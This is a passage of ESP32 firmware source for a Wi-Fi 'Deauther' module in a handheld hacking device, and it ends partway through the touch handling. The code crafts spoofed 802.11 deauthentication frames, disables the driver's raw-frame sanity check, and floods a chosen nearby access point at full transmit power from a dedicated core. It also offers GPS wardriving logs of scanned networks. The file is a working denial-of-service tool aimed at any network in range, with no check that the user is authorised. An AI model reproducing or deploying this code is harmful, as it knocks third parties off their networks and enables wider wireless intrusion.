// ===========================================================================
// HailCat Deauther - split out of wifi_attacks.cpp (Stage 4).
// Body is verbatim, including the namespace wrapper.
#include "wifi/wifi_common.h"
#include "wifi_attacks.h"
#include "shared.h"
#include "touch_buttons.h"
#include "utils.h"
#include "icon.h"
#include "skull_bg.h"
#include "nuke_icon.h"
#include "wardriving.h"
#include "gps_module.h"
#include "spi_manager.h"
#include "portal_pages.h"
#include <SD.h>
#include <Preferences.h>
#include <arduinoFFT.h>
#include "esp_bt.h"

// ===========================================================================

// ═══════════════════════════════════════════════════════════════════════════
// DEAUTHER IMPLEMENTATION
// ═══════════════════════════════════════════════════════════════════════════

namespace Deauther {

// Deauthentication frame template
static uint8_t deauth_frame_default[26] = {
    0xC0, 0x00,                         // type, subtype c0: deauth
    0x00, 0x00,                         // duration
    0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, // receiver (target)
    0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, // source (ap)
    0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, // BSSID (ap)
    0x00, 0x00,                         // fragment & sequence
    0x01, 0x00                          // reason code
};
static uint8_t deauth_frame[sizeof(deauth_frame_default)];

// State variables
static bool initialized = false;
static bool exitRequested = false;
static volatile bool attackRunning = false;
static bool scanning = false;
static bool wardrivingEnabled = false;  // Wardriving mode toggle

static volatile uint32_t packetCount = 0;
static volatile uint32_t successCount = 0;
static volatile uint32_t consecutiveFailures = 0;

static wifi_ap_record_t selectedAp;
static uint8_t selectedChannel = 0;
static int selectedApIndex = -1;
static int networkCount = 0;
static wifi_ap_record_t* apList = nullptr;

static int currentPage = 0;
static int highlightedIndex = 0;
static volatile int packetsPerBurst = 10;
static const int networksPerPage = 14;  // MATCHES ORIGINAL ESP32-DIV

// Pre-set target from WifiScan handoff
static bool targetPreset = false;

// Track whether we're in raw ESP-IDF APSTA mode (for deauth) vs Arduino mode (for scan)
static bool inAttackMode = false;

// ═══════════════════════════════════════════════════════════════════════════
// DUAL-CORE ENGINE — Core 0 does deauth TX, Core 1 does display + touch
// Same proven architecture as BLE Jammer / WLAN Jammer / Beacon Spammer
// ═══════════════════════════════════════════════════════════════════════════
static TaskHandle_t dtTxTaskHandle = NULL;
static volatile bool dtTxTaskRunning = false;
static volatile bool dtTxTaskDone = false;
static volatile bool dtHeapLow = false;

// Switch to raw ESP-IDF APSTA mode for deauth frame injection
// esp_wifi_80211_tx(WIFI_IF_AP) requires an active AP interface
// Must call WiFi.mode(WIFI_OFF) first to cleanly shut down Arduino WiFi
static void initAttackMode() {
    WiFi.mode(WIFI_OFF);    // Clean Arduino shutdown, sets _esp_wifi_started=false
    delay(50);
    esp_wifi_stop();
    esp_wifi_deinit();
    delay(50);

    wifi_init_config_t cfg = WIFI_INIT_CONFIG_DEFAULT();
    esp_wifi_init(&cfg);
    esp_wifi_set_storage(WIFI_STORAGE_RAM);
    esp_wifi_set_mode(WIFI_MODE_APSTA);
    esp_wifi_start();

    // Configure hidden AP so WIFI_IF_AP is actually active for raw frame TX
    // Without this, esp_wifi_80211_tx(WIFI_IF_AP, ...) silently fails
    wifi_config_t ap_config = {};
    strncpy((char*)ap_config.ap.ssid, "HailCat", sizeof(ap_config.ap.ssid));
    ap_config.ap.ssid_len = 9;
    ap_config.ap.ssid_hidden = 1;
    ap_config.ap.max_connection = 0;
    ap_config.ap.authmode = WIFI_AUTH_OPEN;
    ap_config.ap.beacon_interval = 60000;
    esp_wifi_set_config(WIFI_IF_AP, &ap_config);

    esp_wifi_set_max_tx_power(82);
    esp_wifi_set_ps(WIFI_PS_NONE);
    inAttackMode = true;

    #if CYD_DEBUG
    Serial.println("[DEAUTH] initAttackMode: raw ESP-IDF APSTA + hidden AP ready");
    #endif
}

// Tear down raw ESP-IDF mode so Arduino WiFi works again for scanning
// After this, WiFi.mode(WIFI_STA) in scanNetworks() will properly reinit
static void exitAttackMode() {
    if (!inAttackMode) return;
    esp_wifi_stop();
    esp_wifi_deinit();
    delay(50);
    inAttackMode = false;

    #if CYD_DEBUG
    Serial.println("[DEAUTH] exitAttackMode: raw ESP-IDF torn down");
    #endif
}

// Skull spinner state for attack animation
static int skullFrame = 0;

// All 8 skull icons in array (the set the main menu used before the snowflake)
static const unsigned char* skullIcons[] = {
    bitmap_icon_skull_wifi,
    bitmap_icon_skull_bluetooth,
    bitmap_icon_skull_jammer,
    bitmap_icon_skull_subghz,
    bitmap_icon_skull_ir,
    bitmap_icon_skull_tools,
    bitmap_icon_skull_setting,
    bitmap_icon_skull_about
};
static const int numSkulls = 8;

// Override Wi-Fi sanity check for raw frame injection
extern "C" int ieee80211_raw_frame_sanity_check(int32_t arg, int32_t arg2, int32_t arg3) {
    return 0;
}

// Send raw 802.11 frame
static void sendRawFrame(const uint8_t* frame, int size) {
    esp_err_t res = esp_wifi_80211_tx(WIFI_IF_AP, frame, size, false);
    packetCount++;
    if (res == ESP_OK) {
        successCount++;
        consecutiveFailures = 0;
    } else {
        consecutiveFailures++;
    }
}

// Send deauth frame to target
static void sendDeauthFrame(const wifi_ap_record_t* ap, uint8_t chan) {
    esp_wifi_set_channel(chan, WIFI_SECOND_CHAN_NONE);

    memcpy(deauth_frame, deauth_frame_default, sizeof(deauth_frame_default));
    memcpy(&deauth_frame[10], ap->bssid, 6);  // Source: AP BSSID
    memcpy(&deauth_frame[16], ap->bssid, 6);  // BSSID
    deauth_frame[24] = 7;  // Reason code

    sendRawFrame(deauth_frame, sizeof(deauth_frame));
}

// ───────────────────────────────────────────────────────────────────────────
// Core 0 TX Task — Deauth attack (tight loop, no display, no touch)
// Sends deauth frames at maximum rate. Core 1 handles all UI.
// ───────────────────────────────────────────────────────────────────────────
static void dtTxTask(void* param) {
    #if CYD_DEBUG
    Serial.println("[DEAUTH] Core 0: TX task started");
    #endif

    // Set channel once — doesn't change during attack
    esp_wifi_set_channel(selectedChannel, WIFI_SECOND_CHAN_NONE);

    while (dtTxTaskRunning) {
        // Heap safety — signal Core 1 and bail if dangerously low
        if (ESP.getFreeHeap() < 20000) {
            dtHeapLow = true;
            #if CYD_DEBUG
            Serial.println("[DEAUTH] Core 0: HEAP LOW — stopping TX task");
            #endif
            break;
        }

        // Consecutive failure recovery — restart WiFi on Core 0
        if (consecutiveFailures > 10) {
            #if CYD_DEBUG
            Serial.println("[DEAUTH] Core 0: 10+ failures — restarting WiFi");
            #endif
            esp_wifi_stop();
            vTaskDelay(200 / portTICK_PERIOD_MS);
            esp_wifi_start();
            vTaskDelay(200 / portTICK_PERIOD_MS);
            esp_wifi_set_channel(selectedChannel, WIFI_SECOND_CHAN_NONE);
            consecutiveFailures = 0;
        }

        // Send burst — batch size controlled by volatile packetsPerBurst
        int burst = packetsPerBurst;
        for (int i = 0; i < burst && dtTxTaskRunning; i++) {
            sendDeauthFrame(&selectedAp, selectedChannel);
        }

        // Yield after each burst to feed watchdog
        vTaskDelay(1);
    }

    #if CYD_DEBUG
    Serial.println("[DEAUTH] Core 0: TX task exiting");
    #endif

    dtTxTaskDone = true;
    vTaskDelete(NULL);
}

static void startDeauthTask() {
    dtTxTaskDone = false;
    dtHeapLow = false;
    dtTxTaskRunning = true;
    xTaskCreatePinnedToCore(dtTxTask, "DeauthTX", 8192, NULL, 1, &dtTxTaskHandle, 0);

    #if CYD_DEBUG
    Serial.printf("[DEAUTH] DUAL-CORE Started — CH: %d, Burst: %d, Core 0 TX task launched\n",
                  selectedChannel, (int)packetsPerBurst);
    #endif
}

static void stopDeauthTask() {
    dtTxTaskRunning = false;

    if (dtTxTaskHandle) {
        unsigned long waitStart = millis();
        while (!dtTxTaskDone && (millis() - waitStart < 500)) {
            vTaskDelay(10 / portTICK_PERIOD_MS);
        }
        dtTxTaskHandle = NULL;
    }

    #if CYD_DEBUG
    Serial.println("[DEAUTH] Core 0 TX task stopped");
    #endif
}

// Compare function for sorting APs by RSSI
static int compareAp(const void* a, const void* b) {
    wifi_ap_record_t* ap1 = (wifi_ap_record_t*)a;
    wifi_ap_record_t* ap2 = (wifi_ap_record_t*)b;
    return ap2->rssi - ap1->rssi;  // Descending order
}

// Draw button - HAILCAT THEME (cyan text on dark bg)
static void drawButton(int x, int y, int w, int h, const char* label, bool highlight, bool disabled) {
    uint16_t bgColor = disabled ? HALEHOUND_PANEL : HALEHOUND_DARK;
    uint16_t borderColor = highlight ? HALEHOUND_HOTPINK : HALEHOUND_MAGENTA;
    uint16_t textColor = highlight ? HALEHOUND_HOTPINK : HALEHOUND_MAGENTA;

    tft.fillRect(x, y, w, h, bgColor);
    tft.drawRect(x, y, w, h, borderColor);
    tft.setTextColor(textColor, bgColor);
    tft.setTextSize(1);

    int16_t textWidth = strlen(label) * 6;
    int16_t textX = x + (w - textWidth) / 2;
    int16_t textY = y + (h - 8) / 2 + 2;
    tft.setCursor(textX, textY);
    tft.print(label);
}

// Draw tab bar at bottom - MATCHES ORIGINAL ESP32-DIV
static void drawTabBar(const char* leftButton, bool leftDisabled, const char* prevButton, bool prevDisabled, const char* nextButton, bool nextDisabled) {
    const int tabY = SCREEN_HEIGHT - 16;
    const int tabBtnW = SCALE_W(57);
    tft.fillRect(0, tabY, SCREEN_WIDTH, 16, HALEHOUND_PANEL);

    if (leftButton[0]) {
        drawButton(0, tabY, tabBtnW, 16, leftButton, false, leftDisabled);
    }
    if (prevButton[0]) {
        drawButton(SCALE_X(117), tabY, tabBtnW, 16, prevButton, false, prevDisabled);
    }
    if (nextButton[0]) {
        drawButton(SCALE_X(177), tabY, tabBtnW, 16, nextButton, false, nextDisabled);
    }
}

// Draw UI - MATCHES ORIGINAL ESP32-DIV (Deauther has 2 icons: rescan, back)
static void drawDeautherUI() {
#define DT_ICON_SIZE 16
    static int iconY = ICON_BAR_Y;

    // Icon bar background - HAILCAT DARK
    tft.fillRect(0, ICON_BAR_Y, SCREEN_WIDTH, ICON_BAR_H, HALEHOUND_DARK);

    // Draw bitmap icons
    // Back at x=10, Wardriving at scaled 190, Rescan at scaled 220
    tft.drawBitmap(10, iconY, bitmap_icon_go_back, DT_ICON_SIZE, DT_ICON_SIZE, HALEHOUND_MAGENTA);
    tft.drawBitmap(SCALE_X(220), iconY, bitmap_icon_undo, DT_ICON_SIZE, DT_ICON_SIZE, HALEHOUND_MAGENTA);

    // Wardriving toggle icon (antenna icon - lit when active)
    uint16_t wdColor = wardrivingEnabled ? HALEHOUND_HOTPINK : HALEHOUND_GUNMETAL;
    tft.drawBitmap(SCALE_X(190), iconY, bitmap_icon_antenna, DT_ICON_SIZE, DT_ICON_SIZE, wdColor);

    // Separator line
    tft.drawLine(0, ICON_BAR_BOTTOM, SCREEN_WIDTH, ICON_BAR_BOTTOM, HALEHOUND_HOTPINK);
}

// Glitch title
static void drawHeader() {
    drawGlitchText(SCALE_Y(55), "DEAUTHER", fontStatus());
}

// Draw network list screen - CLEAN like WifiScan
static void drawScanScreen() {
    // Clear entire content area
    tft.fillRect(0, ICON_BAR_BOTTOM + 1, SCREEN_WIDTH, SCREEN_HEIGHT - ICON_BAR_BOTTOM - 1, HALEHOUND_BLACK);
    drawDeautherUI();
    drawHeader();

    tft.setTextSize(1);

    if (scanning) {
        tft.setTextColor(HALEHOUND_MAGENTA);
        tft.setCursor(10, SCALE_Y(68));
        tft.print("Scanning...");
        return;
    }

    if (networkCount == 0) {
        tft.setTextColor(HALEHOUND_MAGENTA);
        tft.setCursor(10, SCALE_Y(68));
        tft.print("No networks found");
        return;
    }

    // Header row
    tft.setTextColor(HALEHOUND_MAGENTA);
    tft.setCursor(5, SCALE_Y(64));
    tft.print("Found: ");
    tft.print(networkCount);

    int totalPages = (networkCount + networksPerPage - 1) / networksPerPage;
    tft.setCursor(SCALE_X(180), SCALE_Y(64));
    tft.print("Pg");
    tft.print(currentPage + 1);
    tft.print("/");
    tft.print(totalPages);

    // Network list
    const int listStartY = SCALE_Y(72);
    const int rowHeight = SCALE_H(16);
    const int listEndY = SCREEN_HEIGHT - 25;
    int y = listStartY;
    int startIdx = currentPage * networksPerPage;
    int endIdx = min(startIdx + networksPerPage, networkCount);

    for (int i = startIdx; i < endIdx && y < listEndY; i++) {
        // Highlight selected row
        if (i == highlightedIndex && selectedApIndex == -1) {
            tft.fillRect(0, y - 1, SCREEN_WIDTH, rowHeight, HALEHOUND_DARK);
            tft.setTextColor(HALEHOUND_HOTPINK);
        } else if (apList[i].authmode == WIFI_AUTH_OPEN) {
            tft.setTextColor(HALEHOUND_HOTPINK);
        } else {
            tft.setTextColor(HALEHOUND_CYAN_BRIGHT);  // Bright cyan
        }

        // Network number
        tft.setCursor(2, y);
        if (i + 1 < 10) tft.print("0");
        tft.print(i + 1);
        tft.print(" ");

        // SSID (max chars based on screen width)
        int maxChars = (SCREEN_WIDTH > 240) ? 20 : 14;
        char ssid[21];
        strncpy(ssid, (char*)apList[i].ssid, maxChars);
        ssid[maxChars] = '\0';
        tft.print(ssid);

        // RSSI on right side
        tft.setCursor(SCALE_X(180), y);
        tft.print(apList[i].rssi);
        tft.print(" ");
        tft.print(apList[i].primary);

        y += rowHeight;
    }

    // Bottom tab bar
    bool prevDisabled = currentPage == 0;
    bool nextDisabled = (currentPage + 1) * networksPerPage >= networkCount;
    drawTabBar("Rescan", false, "Prev", prevDisabled, "Next", nextDisabled);
}

// Draw row of skulls that flash in sequence - teal to pink wave - MATCHES ORIGINAL
static void drawSkullSpinner() {
    const int skullTotalW = numSkulls * 16 + (numSkulls - 1) * SCALE_W(10);
    const int startX = (SCREEN_WIDTH - skullTotalW) / 2;
    const int skullY = SCALE_Y(195);
    const int spacing = 16 + SCALE_W(10);  // 16px icon + scaled gap

    if (attackRunning) {
        // Wave effect - each skull gets a different phase
        for (int i = 0; i < numSkulls; i++) {
            int phase = (skullFrame + i) % 8;

            // Gradient from teal to pink based on phase
            uint16_t skullColor;
            if (phase < 4) {
                // Teal to pink transition
                float ratio = phase / 3.0f;
                uint8_t r = (uint8_t)(ratio * 255);
                uint8_t g = 207 - (uint8_t)(ratio * (207 - 28));
                uint8_t b = 255 - (uint8_t)(ratio * (255 - 82));
                skullColor = tft.color565(r, g, b);
            } else {
                // Pink to teal transition
                float ratio = (phase - 4) / 3.0f;
                uint8_t r = 255 - (uint8_t)(ratio * 255);
                uint8_t g = 28 + (uint8_t)(ratio * (207 - 28));
                uint8_t b = 82 + (uint8_t)(ratio * (255 - 82));
                skullColor = tft.color565(r, g, b);
            }

            int x = startX + (i * spacing);
            tft.fillRect(x, skullY, 16, 16, HALEHOUND_BLACK);
            tft.drawBitmap(x, skullY, skullIcons[i], 16, 16, skullColor);
        }
        skullFrame++;
    } else {
        // Idle - all gray
        for (int i = 0; i < numSkulls; i++) {
            int x = startX + (i * spacing);
            tft.fillRect(x, skullY, 16, 16, HALEHOUND_BLACK);
            tft.drawBitmap(x, skullY, skullIcons[i], 16, 16, HALEHOUND_PANEL);
        }
    }
}

// Draw label above skulls - MATCHES ORIGINAL
static void drawSpinnerLabel() {
    const int lblY = SCALE_Y(225);
    tft.fillRect(10, lblY, CONTENT_INNER_W, 15, HALEHOUND_BLACK);
    tft.setCursor(SCALE_X(85), lblY + 3);
    tft.setTextColor(attackRunning ? HALEHOUND_HOTPINK : HALEHOUND_GUNMETAL);
    tft.setTextSize(1);
    tft.print(attackRunning ? "ATTACKING" : "IDLE");
}

// Lightweight stats update - only redraws stats area, not whole screen
static void updateAttackStats() {
    char buf[64];

    // Clear stats area only
    const int statsY = SCALE_Y(112);
    const int statsSpacing = SCALE_H(15);
    tft.fillRect(10, statsY, SCALE_W(200), SCALE_H(50), HALEHOUND_BLACK);

    // Status
    tft.setCursor(10, statsY);
    tft.setTextColor(attackRunning ? HALEHOUND_HOTPINK : HALEHOUND_GUNMETAL);
    tft.println(attackRunning ? "Status: Running" : "Status: Stopped");

    // Packets
    snprintf(buf, sizeof(buf), "Packets: %lu", packetCount);
    tft.setCursor(10, statsY + statsSpacing);
    tft.setTextColor(HALEHOUND_MAGENTA);
    tft.println(buf);

    // Success rate
    float success_rate = (packetCount > 0) ? (float)successCount / packetCount * 100 : 0;
    snprintf(buf, sizeof(buf), "Success: %.1f%%", success_rate);
    tft.setCursor(10, statsY + statsSpacing * 2);
    tft.println(buf);

    // Heap
    snprintf(buf, sizeof(buf), "Heap: %u", ESP.getFreeHeap());
    tft.setCursor(10, statsY + statsSpacing * 3);
    tft.println(buf);
}

// Draw attack screen - MATCHES ORIGINAL ESP32-DIV EXACTLY
static void drawAttackScreen() {
    tft.drawLine(0, ICON_BAR_TOP, SCREEN_WIDTH, ICON_BAR_TOP, HALEHOUND_MAGENTA);
    tft.fillRect(0, ICON_BAR_BOTTOM + 1, SCREEN_WIDTH, SCREEN_HEIGHT, HALEHOUND_BLACK);
    tft.setTextSize(1);

    drawDeautherUI();
    drawHeader();

    char buf[64];
    const int lineH = SCALE_H(15);

    // Target info
    tft.setTextColor(HALEHOUND_BRIGHT);
    snprintf(buf, sizeof(buf), "Target: %s", selectedAp.ssid);
    tft.setCursor(10, SCALE_Y(62));
    tft.println(buf);

    tft.setTextColor(HALEHOUND_MAGENTA);
    snprintf(buf, sizeof(buf), "BSSID: %02X:%02X:%02X:%02X:%02X:%02X",
             selectedAp.bssid[0], selectedAp.bssid[1], selectedAp.bssid[2],
             selectedAp.bssid[3], selectedAp.bssid[4], selectedAp.bssid[5]);
    tft.setCursor(10, SCALE_Y(82));
    tft.println(buf);

    const char* auth;
    switch (selectedAp.authmode) {
        case WIFI_AUTH_OPEN: auth = "OPEN"; break;
        case WIFI_AUTH_WPA_PSK: auth = "WPA-PSK"; break;
        case WIFI_AUTH_WPA2_PSK: auth = "WPA2-PSK"; break;
        case WIFI_AUTH_WPA_WPA2_PSK: auth = "WPA/WPA2-PSK"; break;
        default: auth = "Unknown"; break;
    }
    snprintf(buf, sizeof(buf), "Auth: %s", auth);
    tft.setCursor(10, SCALE_Y(97));
    tft.println(buf);

    // Attack status
    const int statsBaseY = SCALE_Y(112);
    tft.setCursor(10, statsBaseY);
    tft.setTextColor(attackRunning ? HALEHOUND_HOTPINK : HALEHOUND_GUNMETAL);
    tft.println(attackRunning ? "Status: Running" : "Status: Stopped");

    // Stats
    snprintf(buf, sizeof(buf), "Packets: %lu", packetCount);
    tft.setCursor(10, statsBaseY + lineH);
    tft.setTextColor(HALEHOUND_MAGENTA);
    tft.println(buf);

    float rate = (packetCount > 0) ? (float)successCount / packetCount * 100 : 0;
    snprintf(buf, sizeof(buf), "Success: %.1f%%", rate);
    tft.setCursor(10, statsBaseY + lineH * 2);
    tft.println(buf);

    snprintf(buf, sizeof(buf), "Heap: %u", ESP.getFreeHeap());
    tft.setCursor(10, statsBaseY + lineH * 3);
    tft.println(buf);

    // Packet burst selector: [-] count [+] - HAILCAT THEME
    const int burstY = SCALE_Y(177);
    tft.setCursor(10, burstY + 5);
    tft.setTextColor(HALEHOUND_MAGENTA);
    tft.print("Burst: ");

    // Draw [-] button
    tft.fillRect(SCALE_X(70), burstY, SCALE_W(30), 20, HALEHOUND_PANEL);
    tft.drawRect(SCALE_X(70), burstY, SCALE_W(30), 20, HALEHOUND_MAGENTA);
    tft.setCursor(SCALE_X(82), burstY + 5);
    tft.setTextColor(HALEHOUND_BRIGHT);
    tft.print("-");

    // Draw count
    tft.fillRect(SCALE_X(105), burstY, SCALE_W(40), 20, HALEHOUND_BLACK);
    tft.setCursor(SCALE_X(115), burstY + 5);
    tft.setTextColor(HALEHOUND_HOTPINK);
    snprintf(buf, sizeof(buf), "%d", packetsPerBurst);
    tft.print(buf);

    // Draw [+] button
    tft.fillRect(SCALE_X(150), burstY, SCALE_W(30), 20, HALEHOUND_PANEL);
    tft.drawRect(SCALE_X(150), burstY, SCALE_W(30), 20, HALEHOUND_MAGENTA);
    tft.setCursor(SCALE_X(162), burstY + 5);
    tft.setTextColor(HALEHOUND_BRIGHT);
    tft.print("+");

    // Skull activity indicator - MATCHES ORIGINAL
    drawSkullSpinner();
    drawSpinnerLabel();

    // Bottom tab bar - MATCHES ORIGINAL
    const char* buttons[] = {attackRunning ? "Stop" : "Start", "Back"};
    drawTabBar(buttons[0], false, "", true, buttons[1], false);
}

bool scanNetworks() {
    Serial.println("[DEAUTH] ====== scanNetworks BEGIN ======");
    scanning = true;
    currentPage = 0;
    drawScanScreen();

    // If coming back from attack mode, tear down raw ESP-IDF first
    if (inAttackMode) {
        exitAttackMode();
    }

    // Use Arduino WiFi API for scanning — reliable, no event handler conflicts
    // Raw esp_wifi_scan_get_ap_records() gets results stolen by Arduino's
    // WIFI_EVENT_SCAN_DONE handler. WiFi.scanNetworks() works through that handler.
    WiFi.mode(WIFI_STA);
    WiFi.disconnect();
    delay(100);

    int n = WiFi.scanNetworks(false, true);  // blocking, show hidden
    Serial.printf("[DEAUTH] WiFi.scanNetworks found %d networks\n", n);

    if (n <= 0) {
        WiFi.scanDelete();
        scanning = false;
        networkCount = 0;
        return false;
    }

    // Free old list and allocate for new results
    if (apList) free(apList);
    networkCount = (n > 64) ? 64 : n;  // Cap to reasonable number
    apList = (wifi_ap_record_t*)malloc(networkCount * sizeof(wifi_ap_record_t));
    if (!apList) {
        networkCount = 0;
        WiFi.scanDelete();
        scanning = false;
        return false;
    }

    // Copy results from Arduino API into ESP-IDF struct (used by attack code)
    for (int i = 0; i < networkCount; i++) {
        memset(&apList[i], 0, sizeof(wifi_ap_record_t));
        uint8_t* bssid = WiFi.BSSID(i);
        if (bssid) memcpy(apList[i].bssid, bssid, 6);
        String ssid = WiFi.SSID(i);
        strncpy((char*)apList[i].ssid, ssid.c_str(), 32);
        apList[i].ssid[32] = '\0';
        apList[i].rssi = WiFi.RSSI(i);
        apList[i].primary = WiFi.channel(i);
        apList[i].authmode = (wifi_auth_mode_t)WiFi.encryptionType(i);
    }

    WiFi.scanDelete();

    qsort(apList, networkCount, sizeof(wifi_ap_record_t), compareAp);

    scanning = false;
    highlightedIndex = 0;

    Serial.printf("[DEAUTH] Scan complete: %d networks\n", networkCount);

    return true;
}

void setup() {
    #if CYD_DEBUG
    Serial.println("[DEAUTH] Initializing Deauther...");
    #endif

    // Always redraw screen on entry
    tft.fillScreen(HALEHOUND_BLACK);
    drawStatusBar();
    exitRequested = false;

    // Skip hardware init if already done
    if (initialized) {
        // Just rescan and redraw
        scanNetworks();
        if (wardrivingEnabled && networkCount > 0) {
            gpsUpdate();
            wardrivingLogScan(apList, networkCount);
        }
        drawScanScreen();
        return;
    }

    // NVS init (needed once for WiFi subsystem)
    esp_err_t ret = nvs_flash_init();
    if (ret == ESP_ERR_NVS_NO_FREE_PAGES || ret == ESP_ERR_NVS_NEW_VERSION_FOUND) {
        nvs_flash_erase();
        nvs_flash_init();
    }

    // Check if target was pre-set from WifiScan handoff
    if (targetPreset) {
        // Skip scan, go directly to attack — need raw ESP-IDF APSTA for deauth
        initAttackMode();
        packetCount = 0;
        successCount = 0;
        skullFrame = 0;
        drawAttackScreen();
        targetPreset = false;  // Clear flag after use
        initialized = true;
        return;
    }

    // Scan uses Arduino WiFi API (reliable — no event handler result stealing)
    // Raw ESP-IDF APSTA mode is only activated when user starts the attack
    scanNetworks();
    if (wardrivingEnabled && networkCount > 0) {
        gpsUpdate();
        wardrivingLogScan(apList, networkCount);
    }
    drawScanScreen();

    initialized = true;

    #if CYD_DEBUG
    Serial.println("[DEAUTH] Ready");
    #endif
}

void loop() {
    if (!initialized) return;

    // ═══════════════════════════════════════════════════════════════════════
    // ICON BAR TOUCH HANDLING - MUST BE BEFORE touchButtonsUpdate()!
    // Icons at: Back x=10, Wardriving x=190, Rescan x=220 (all 16px wide)
    // ═══════════════════════════════════════════════════════════════════════
    static unsigned long lastIconTap = 0;
    if (millis() - lastIconTap > 200) {
        uint16_t tx, ty;
        if (getTouchPoint(&tx, &ty)) {
            // Icon bar area
            if (ty >= ICON_BAR_Y && ty <= ICON_BAR_BOTTOM) {
                // Back icon at x=5-30
                if (tx >= 5 && tx <= 30) {
                    consumeTouch();
                    if (selectedApIndex != -1) {
                        if (attackRunning) stopDeauthTask();  // Kill Core 0 task first
                        attackRunning = false;
                        selectedApIndex = -1;
                        exitAttackMode();  // Tear down raw ESP-IDF so Arduino scan works
                        scanNetworks();    // Rescan with Arduino WiFi
                        drawScanScreen();
                    } else {
                        exitRequested = true;
                    }
                    waitForTouchRelease();  // Wait for finger lift
                    lastIconTap = millis();
                    return;
                }
                // Wardriving toggle icon
                else if (tx >= SCALE_X(175) && tx <= SCALE_X(210)) {
                    consumeTouch();
                    wardrivingEnabled = !wardrivingEnabled;
                    if (wardrivingEnabled) {
                        gpsSetup();  // Init GPS if not already
                        if (!wardrivingStart()) {
                            // SD card failed - disable wardriving
                            wardrivingEnabled = false;
                        }
                    } else {
                        wardrivingStop();
                    }
                    drawDeautherUI();  // Redraw icon bar
                    drawScanScreen();
                    waitForTouchRelease();  // Wait for finger lift
                    lastIconTap = millis();
                    return;
                }
                // Rescan icon at right edge
                else if (tx >= (tft.width() - 25) && tx <= tft.width()) {
                    consumeTouch();
                    if (selectedApIndex == -1) {
                        scanNetworks();
                        // Log to wardriving if enabled
                        if (wardrivingEnabled && networkCount > 0) {
                            gpsUpdate();  // Get fresh GPS data
                            wardrivingLogScan(apList, networkCount);
                        }
                        drawScanScreen();
                    }
                    waitForTouchRelease();  // Wait for finger lift
                    lastIconTap = millis();
                    return;
                }
            }
        }
    }

    // Update button states AFTER icon bar handling
    touchButtonsUpdate();

    if (selectedApIndex == -1) {
        // === SCAN SCREEN ===

        if (buttonPressed(BTN_UP)) {
            if (networkCount > 0 && highlightedIndex > 0) {
                highlightedIndex--;
                if (highlightedIndex < currentPage * networksPerPage) {
                    currentPage--;
                }
                drawScanScreen();
            }
        }

        if (buttonPressed(BTN_DOWN)) {
            if (networkCount > 0 && highlightedIndex < networkCount - 1) {
                highlightedIndex++;
                if (highlightedIndex >= (currentPage + 1) * networksPerPage) {
                    currentPage++;
                }
                drawScanScreen();
            }
        }

        if (buttonPressed(BTN_LEFT)) {
            if (currentPage > 0) {
                currentPage--;
                highlightedIndex = currentPage * networksPerPage;
                drawScanScreen();
            }
        }

        if (buttonPressed(BTN_RIGHT)) {
            int totalPages = (networkCount + networksPerPage - 1) / networksPerPage;
            if (currentPage < totalPages - 1) {
                currentPage++;
                highlightedIndex = currentPage * networksPerPage;
                drawScanScreen();
            }
        }

        if (buttonPressed(BTN_SELECT)) {
            if (networkCount > 0 && highlightedIndex < networkCount) {
                selectedApIndex = highlightedIndex;
                selectedAp = apList[highlightedIndex];
                selectedChannel = apList[highlightedIndex].primary;
                packetCount = 0;
                successCount = 0;
                if (!inAttackMode) initAttackMode();  // Switch to raw ESP-IDF for deauth
                drawAttackScreen();
            } else {
                // Rescan
                scanNetworks();
                if (wardrivingEnabled && networkCount > 0) {
                    gpsUpdate();
                    wardrivingLogScan(apList, networkCount);
                }
                drawScanScreen();
            }
        }

        // Touch to select network - matches drawScanScreen layout
        uint16_t tx, ty;
        if (getTouchPoint(&tx, &ty)) {
            const int listTouchStart = SCALE_Y(72);
            const int listTouchEnd = SCREEN_HEIGHT - 25;
            const int touchRowH = SCALE_H(16);
            // Network list touch
            if (!scanning && ty >= listTouchStart && ty < listTouchEnd && networkCount > 0) {
                int index = (ty - listTouchStart) / touchRowH + (currentPage * networksPerPage);
                if (index >= 0 && index < networkCount) {
                    selectedApIndex = index;
                    selectedAp = apList[index];
                    selectedChannel = apList[index].primary;
                    packetCount = 0;
                    successCount = 0;
                    skullFrame = 0;
                    if (!inAttackMode) initAttackMode();  // Switch to raw ESP-IDF for deauth
                    consumeTouch();
                    drawAttackScreen();
                    delay(100);
                }
            }
            // Bottom tab bar touch (bottom 30px)
            else if (!scanning && ty >= (SCREEN_HEIGHT - 30) && ty <= SCREEN_HEIGHT) {
                const int tabY = SCREEN_HEIGHT - 16;
                const int tabBtnW = SCALE_W(57);
                // Rescan button: x=0-btnW
                if (tx >= 0 && tx <= tabBtnW) {
                    drawButton(0, tabY, tabBtnW, 16, "Rescan", true, false);
                    consumeTouch();
                    delay(50);
                    if (scanNetworks()) {
                        if (wardrivingEnabled && networkCount > 0) {
                            gpsUpdate();
                            wardrivingLogScan(apList, networkCount);
                        }
                        highlightedIndex = 0;
                        currentPage = 0;
                        drawScanScreen();
                    }
                }
                // Prev button
                else if (tx >= SCALE_X(117) && tx <= SCALE_X(174)) {
                    if (currentPage > 0) {
                        drawButton(SCALE_X(117), tabY, tabBtnW, 16, "Prev", true, false);
                        currentPage--;
                        if (highlightedIndex >= (currentPage + 1) * networksPerPage) {
                            highlightedIndex = (currentPage + 1) * networksPerPage - 1;
                        }
                        drawScanScreen();
                        consumeTouch();
                        delay(50);
                    }
                }
                // Next button
                else if (tx >= SCALE_X(177) && tx <= SCALE_X(234)) {
                    if ((currentPage + 1) * networksPerPage < networkCount) {
                        drawButton(SCALE_X(177), tabY, tabBtnW, 16, "Next", true, false);
                        currentPage++;
                        if (highlightedIndex < currentPage * networksPerPage) {
                            highlightedIndex = currentPage * networksPerPage;
                        }
                        drawScanScreen();
                        consumeTouch();
                        delay(50);
                    }
                }
            }
        }

    } else {
        // === ATTACK SCREEN ===

        // Touch handling for attack screen - MATCHES ORIGINAL
        uint16_t tx, ty;
        if (getTouchPoint(&tx, &ty)) {
            // [-] button: decrease packet burst count
            const int burstTouchY = SCALE_Y(177);
            if (ty >= burstTouchY && ty <= burstTouchY + 20 && tx >= SCALE_X(70) && tx <= SCALE_X(100)) {
                if (packetsPerBurst > 1) {
                    packetsPerBurst -= (packetsPerBurst >= 10) ? 5 : 1;
                    if (packetsPerBurst < 1) packetsPerBurst = 1;
                    drawAttackScreen();
                    delay(100);
                }
                consumeTouch();
            }
            // [+] button: increase packet burst count
